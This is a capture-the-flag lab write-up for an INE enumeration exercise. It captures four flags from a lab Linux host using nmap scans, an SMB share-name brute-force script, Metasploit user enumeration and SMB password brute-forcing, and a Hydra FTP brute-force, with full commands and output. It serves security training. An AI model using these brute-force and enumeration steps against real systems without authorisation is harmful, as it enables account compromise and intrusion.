# Assessment Methodologies: Enumeration CTF 1

This lab focuses on enumeration techniques to identify and analyze running services on a target Linux machine. The goal is to explore and interact with the machine's services to uncover and capture hidden flags. Participants will apply their knowledge of network and system enumeration to identify misconfigurations, weak credentials, and potential security vulnerabilities.

## Lab Environment

A Linux machine is accessible at target.ine.local. Identify the services running on the machine and capture the flags. The flag is an md5 hash format.

- Flag 1: There is a samba share that allows anonymous access. Wonder what's in there!
- Flag 2: One of the samba users have a bad password. Their private share with the same name as their username is at risk!
- Flag 3: Follow the hint given in the previous flag to uncover this one.
- Flag 4: This is a warning meant to deter unauthorized users from logging in.

> Note: The wordlists located in the following directory will be useful: `/root/Desktop/wordlists`

## Tools

- Nmap
- Metasploit
- Hydra
- enum4linux
- smbclient
- smbmap

## POC

![alt text](image-1.png)

## Solutions

### Flag 1: There is a samba share that allows anonymous access. Wonder what's in there!

First, do nmap scan to identify all the running services and their versions:

```sh
┌──(root㉿INE)-[~]
└─# cat nmap_services.txt 
# Nmap 7.94SVN scan initiated Wed Oct 14 11:16:21 2026 as: nmap -Pn -sV -O -T4 -oN nmap_services.txt target.ine.local
Nmap scan report for target.ine.local (192.127.20.3)
Host is up (0.000040s latency).
Not shown: 997 closed tcp ports (reset)
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
139/tcp open  netbios-ssn Samba smbd 4.6.2
445/tcp open  netbios-ssn Samba smbd 4.6.2
MAC Address: 02:42:C0:7F:14:03 (Unknown)
Device type: general purpose                                                   
Running: Linux 4.X|5.X                                                         
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Wed Oct 14 11:16:33 2026 -- 1 IP address (1 host up) scanned in 12.72 seconds
```

use the following shell script to bruteforce the `shares.txt` file from `/root/Desktop/wordlists`:

```sh
#!/bin/bash

TARGET="target.ine.local"
WORDLIST="/root/Desktop/wordlists/shares.txt"

while read -r SHARE; do
smbclient //TARGET/$SHARE -N -c "ls" &>/dev/null

if [ $? -eq 0 ]; then
echo "[+] Anonymous access allowed for: $SHARE"
fi
done < "$WORDLIST"
```

here's the output:
```sh
┌──(root㉿INE)-[~/Desktop/wordlists]
└─# ./bf_smb_shares.sh 
[+] Anonymous access allowed for: pubfiles
```

we know that the dir accessible via anonymous login is `pubfiles`.

then try logging in to the SAMBA service using `smbclient`:

```sh
┌──(root㉿INE)-[~/Desktop/wordlists]
└─# smbclient -L \\\\target.ine.local\\pubfiles -N

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        IPC$            IPC       IPC Service (target server (Samba, Ubuntu))
Reconnecting with SMB1 for workgroup listing.
smbXcli_negprot_smb1_done: No compatible protocol selected by server.
Protocol negotiation to server target.ine.local (for a protocol between LANMAN1 and NT1) failed: NT_STATUS_INVALID_NETWORK_RESPONSE
Unable to connect with SMB1 -- no workgroup available

┌──(root㉿INE)-[~/Desktop/wordlists]
└─# smbclient \\\\target.ine.local\\pubfiles -N                             
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Wed Oct 14 11:13:44 2026
  ..                                  D        0  Tue Nov 19 10:44:41 2024
  flag1.txt                           N       40  Wed Oct 14 11:13:44 2026

                1981311780 blocks of size 1024. 40786868 blocks available
smb: \> get flag1.txt 
getting file \flag1.txt of size 40 as flag1.txt (19.5 KiloBytes/sec) (average 19.5 KiloBytes/sec)
smb: \> exit

┌──(root㉿INE)-[~/Desktop/wordlists]
└─# cat flag1.txt                                                              
FLAG1{bee988f65b994ea9b75266a1287ea7bc}
```

### Flag 2: One of the samba users have a bad password. Their private share with the same name as their username is at risk!

Use metasploit framework:

using `auxiliary/auxiliary/scanner/smb/smb_enumusers` module the following users are known:

```sh
msf6 > use auxiliary/scanner/smb/smb_enumusers
[*] New in Metasploit 6.4 - This module can target a SESSION or an RHOST
msf6 auxiliary(scanner/smb/smb_enumusers) > show options

Module options (auxiliary/scanner/smb/smb_enumusers):

   Name          Current Setting  Required  Description
   ----          ---------------  --------  -----------
   DB_ALL_USERS  false            no        Add all enumerated usernames to t
                                            he database


   Used when connecting via an existing SESSION:

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SESSION                   no        The session to run this module on


   Used when making a new connection via RHOSTS:

   Name       Current Setting   Required  Description
   ----       ---------------   --------  -----------
   RHOSTS     target.ine.local  no        The target host(s), see https://doc
                                          s.metasploit.com/docs/using-metaspl
                                          oit/basics/using-metasploit.html
   RPORT      445               no        The target port (TCP)
   SMBDomain  .                 no        The Windows domain to use for authe
                                          ntication
   SMBPass                      no        The password for the specified user
                                          name
   SMBUser                      no        The username to authenticate as
   THREADS    1                 yes       The number of concurrent threads (m
                                          ax one per host)


View the full module info with the info, or info -d command.

msf6 auxiliary(scanner/smb/smb_enumusers) > run

[*] 192.127.20.3:445 - Using automatically identified domain: TARGET
[+] 192.127.20.3:445 - TARGET [ josh, nancy, bob ] ( LockoutTries=0 PasswordMin=5 )
[+] 192.127.20.3:445 - Builtin [  ] ( LockoutTries=0 PasswordMin=5 )
[*] target.ine.local:445 - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

we then try bruteforcing the password using the module `auxiliary/scanner/smb/smb_enumshares`:

```sh
msf6 auxiliary(scanner/smb/smb_enumusers) > search smb_login

Matching Modules
================

   #  Name                             Disclosure Date  Rank    Check  Description
   -  ----                             ---------------  ----    -----  -----------
   0  auxiliary/scanner/smb/smb_login  .                normal  No     SMB Login Check Scanner


Interact with a module by name or index. For example info 0, use 0 or use auxiliary/scanner/smb/smb_login                                                     

msf6 auxiliary(scanner/smb/smb_enumusers) > use 0
[*] New in Metasploit 6.4 - The CreateSession option within this module can open an interactive session
msf6 auxiliary(scanner/smb/smb_login) > set SMBUser josh
SMBUser => josh
msf6 auxiliary(scanner/smb/smb_login) > set PASS_FILE /root/Desktop/wordlists/unix_passwords.txt
PASS_FILE => /root/Desktop/wordlists/unix_passwords.txt
msf6 auxiliary(scanner/smb/smb_login) > run

[*] 192.127.20.3:445      - 192.127.20.3:445 - Starting SMB login bruteforce
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:admin',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:123456',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:12345',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:123456789',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:password',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:iloveyou',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:princess',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:1234567',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:12345678',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:abc123',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:nicole',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:daniel',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:babygirl',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:monkey',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:lovely',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:jessica',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:654321',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:michael',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:ashley',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:qwerty',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:111111',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:iloveu',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:000000',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:michelle',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:tigger',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:sunshine',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:chocolate',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:password1',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:soccer',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:anthony',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:friends',
[-] 192.127.20.3:445      - 192.127.20.3:445 - Failed: '.\josh:butterfly',
[+] 192.127.20.3:445      - 192.127.20.3:445 - Success: '.\josh:purple'
[*] target.ine.local:445  - Scanned 1 of 1 hosts (100% complete)
[*] target.ine.local:445  - Bruteforce completed, 1 credential was successful.
[*] target.ine.local:445  - You can open an SMB session with these credentials and CreateSession set to true
[*] Auxiliary module execution completed
```

now, we know the credential for SAMBA on port 445 is `'.\josh:purple'`

now we try listing the content of `josh` using SMBClient:

```sh
┌──(root㉿INE)-[~]
└─# smbclient \\\\target.ine.local\\josh -U josh --password=purple
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Wed Oct 14 11:13:44 2026
  ..                                  D        0  Tue Nov 19 10:44:41 2024
  flag2.txt                           N      119  Wed Oct 14 11:13:44 2026

                1981311780 blocks of size 1024. 41050412 blocks available
smb: \> cat flag2.
cat: command not found
smb: \> get flag2.txt 
getting file \flag2.txt of size 119 as flag2.txt (116.2 KiloBytes/sec) (average 116.2 KiloBytes/sec)
smb: \> exit

┌──(root㉿INE)-[~]
└─# ls
Desktop    Downloads  Music              Pictures  Templates          Videos
Documents  flag2.txt  nmap_services.txt  Public    thinclient_drives

┌──(root㉿INE)-[~]
└─# cat flag2.txt 
FLAG2{560e66638e6c46d788f66d09650623f6}

Psst! I heard there is an FTP service running. Find it and check the banner.
```

### Flag 3: Follow the hint given in the previous flag to uncover this one.

From the previous content of `flag2.txt`:

```txt
┌──(root㉿INE)-[~]
└─# cat flag2.txt 
FLAG2{560e66638e6c46d788f66d09650623f6}

Psst! I heard there is an FTP service running. Find it and check the banner.
```

we should investigate FTP service using nmap scan of all the ports (bc we couldn't identify the FTP from top 1000 ports scan):

```sh
┌──(root㉿INE)-[~/Desktop/wordlists]
└─# nmap -Pn -sV -O -T4 -p- target.ine.local -oN nmap_all_tcp_ports.txt
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-14 11:50 IST
Nmap scan report for target.ine.local (192.127.20.3)
Host is up (0.000043s latency).
Not shown: 65531 closed tcp ports (reset)
PORT     STATE SERVICE     VERSION
22/tcp   open  ssh         OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
139/tcp  open  netbios-ssn Samba smbd 4.6.2
445/tcp  open  netbios-ssn Samba smbd 4.6.2
5554/tcp open  ftp         vsftpd 2.0.8 or later
MAC Address: 02:42:C0:7F:14:03 (Unknown)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop
Service Info: Host: blah; OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 14.94 seconds
```

now we know that the FTP is running on port 5554

since on version detection using nmap it's written as `vsftpd 2.0.8 or later` we'll try to find the exact version of the ftp service using msfconsole:

```sh
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > search ftp_version

Matching Modules
================

   #  Name                               Disclosure Date  Rank    Check  Description
   -  ----                               ---------------  ----    -----  -----------
   0  auxiliary/scanner/ftp/ftp_version  .                normal  No     FTP Version Scanner


Interact with a module by name or index. For example info 0, use 0 or use auxiliary/scanner/ftp/ftp_version                                                   

msf6 exploit(unix/ftp/vsftpd_234_backdoor) > use 0
msf6 auxiliary(scanner/ftp/ftp_version) > show options

Module options (auxiliary/scanner/ftp/ftp_version):

   Name     Current Setting      Required  Description
   ----     ---------------      --------  -----------
   FTPPASS  mozilla@example.com  no        The password for the specified use
                                           rname
   FTPUSER  anonymous            no        The username to authenticate as
   RHOSTS   target.ine.local     yes       The target host(s), see https://do
                                           cs.metasploit.com/docs/using-metas
                                           ploit/basics/using-metasploit.html
   RPORT    21                   yes       The target port (TCP)
   THREADS  1                    yes       The number of concurrent threads (
                                           max one per host)


View the full module info with the info, or info -d command.

msf6 auxiliary(scanner/ftp/ftp_version) > set RPORT 5554
RPORT => 5554
msf6 auxiliary(scanner/ftp/ftp_version) > run

[+] 192.127.20.3:5554     - FTP Banner: '220 Welcome to blah FTP service. Reminder to users, specifically ashley, alice and amanda to change their weak passwords immediately!!!\x0d\x0a'
[*] target.ine.local:5554 - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

even tho no actual ftp version is shown, the output is interesting bc it contains string `"Reminder to users, specifically ashley, alice and amanda to change their weak passwords immediately!!!"`

so the logical next step would be bruteforcing the above users using Hydra:

```sh
┌──(root㉿INE)-[~]
└─# hydra -L /root/Desktop/wordlists/ftp_users.txt -P /root/Desktop/wordlists/unix_passwords.txt target.ine.local -s 5554 -V ftp -o ftp_bruteforce.txt
```

here's the result:
```sh
┌──(root㉿INE)-[~]
└─# cat ftp_bruteforce.txt                                                     
# Hydra v9.5 run at 2026-10-14 12:19:54 on target.ine.local ftp (hydra -L /root/Desktop/wordlists/ftp_users.txt -P /root/Desktop/wordlists/unix_passwords.txt -s 5554 -V -o ftp_bruteforce.txt target.ine.local ftp)
[5554][ftp] host: target.ine.local   login: alice   password: pretty
```

we now try to login to the ftp service:

```sh
┌──(root㉿INE)-[~/Desktop/wordlists]
└─# ftp alice@target.ine.local -P 5554
Connected to target.ine.local.
220 Welcome to blah FTP service. Reminder to users, specifically ashley, alice and amanda to change their weak passwords immediately!!!
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||8849|)
150 Here comes the directory listing.
-rw-rw-r--    1 0        0              40 Oct 14 05:43 flag3.txt
226 Directory send OK.
ftp> cat flag3
?Invalid command.
ftp> get flag3.txt
local: flag3.txt remote: flag3.txt
229 Entering Extended Passive Mode (|||19255|)
150 Opening BINARY mode data connection for flag3.txt (40 bytes).
100% |**********************************|    40      527.87 KiB/s    00:00 ETA
226 Transfer complete.
40 bytes received in 00:00 (122.06 KiB/s)
ftp> exit
221 Goodbye.

┌──(root㉿INE)-[~/Desktop/wordlists]
└─# cat flag3.txt                                                              
FLAG3{eec63bf34a1046b28e107db2fd96164f}
```

### Flag 4: This is a warning meant to deter unauthorized users from logging in.

from our previous nmap services scan, we get the following result:

```sh
┌──(root㉿INE)-[~]
└─# cat nmap_services.txt                                                      
# Nmap 7.94SVN scan initiated Wed Oct 14 11:16:21 2026 as: nmap -Pn -sV -O -T4 -oN nmap_services.txt target.ine.local
Nmap scan report for target.ine.local (192.127.20.3)
Host is up (0.000040s latency).
Not shown: 997 closed tcp ports (reset)
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
139/tcp open  netbios-ssn Samba smbd 4.6.2
445/tcp open  netbios-ssn Samba smbd 4.6.2
MAC Address: 02:42:C0:7F:14:03 (Unknown)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Wed Oct 14 11:16:33 2026 -- 1 IP address (1 host up) scanned in 12.72 seconds
```

we see that port 22 or ssh service is open. we could try logging into the server via ssh:

```sh
┌──(root㉿INE)-[~]
└─# ssh target.ine.local                                                       
The authenticity of host 'target.ine.local (192.127.20.3)' can't be established.
ED25519 key fingerprint is SHA256:qWHJnmTFgrmLKFbmMNRLIr1Y8MVWpqGGxhJ5miFHgnQ.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'target.ine.local' (ED25519) to the list of known hosts.
********************************************************************
*                                                                  *
*            WARNING: Unauthorized access to this system           *
*            is strictly prohibited and may be subject to          *
*            criminal prosecution.                                 *
*                                                                  *
*            This system is for authorized users only.             *
*            All activities on this system are monitored           *
*            and recorded.                                         *
*                                                                  *
*            By accessing this system, you consent to              *
*            such monitoring and recording.                        *
*                                                                  *
*            If you are not an authorized user,                    *
*            disconnect immediately.                               *
*                                                                  *
********************************************************************
*                                                                  *
*    Is this what you're looking for?: FLAG4{b9ca7331d9cb4fa489ea25291d3d36f5}       *
*                                                                  *
********************************************************************
root@target.ine.local's password:
```

we got the flag `FLAG4{b9ca7331d9cb4fa489ea25291d3d36f5}`.
